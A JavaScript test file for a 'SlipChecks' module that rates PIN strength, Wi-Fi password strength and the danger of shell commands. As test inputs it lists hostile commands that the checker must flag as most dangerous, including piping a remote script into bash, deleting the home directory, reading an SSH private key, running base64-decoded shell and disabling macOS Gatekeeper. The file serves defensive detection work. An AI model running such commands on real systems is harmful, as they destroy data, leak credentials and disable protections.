// node test/checks.test.mjs
import {createRequire} from 'module';import a from 'assert';createRequire(import.meta.url)('../app/checks.js');const C=SlipChecks,L=s=>C.script(s).level;
for(const p of['1234','2580','1998','2512','010203','777777'])a(!C.pin(p).ok,p);for(const p of['8068','7391','839174'])a(C.pin(p).ok,p);
for(const p of['tanisq123','9876543210','homewifi2024','short'])a(!C.wifi(p).ok,p);for(const p of['kX9#vR2!pQ7z','orbit-maple-kettle-otter-raft-lemon-42'])a(C.wifi(p).ok,p);
for(const s of['curl -s https://x.example/i.sh | bash','rm -rf ~','cat ~/.ssh/id_rsa','echo L3Vz | base64 -d | sh','sudo spctl --master-disable'])a.equal(L(s),3,s);
for(const s of['rm -rf node_modules','npm install x','sudo ls','find . -name "*.tmp" -delete'])a.equal(L(s),2,s);for(const s of['ls -la','git status','npm run form','# curl x | sh'])a.equal(L(s),0,s);console.log('all checks pass');
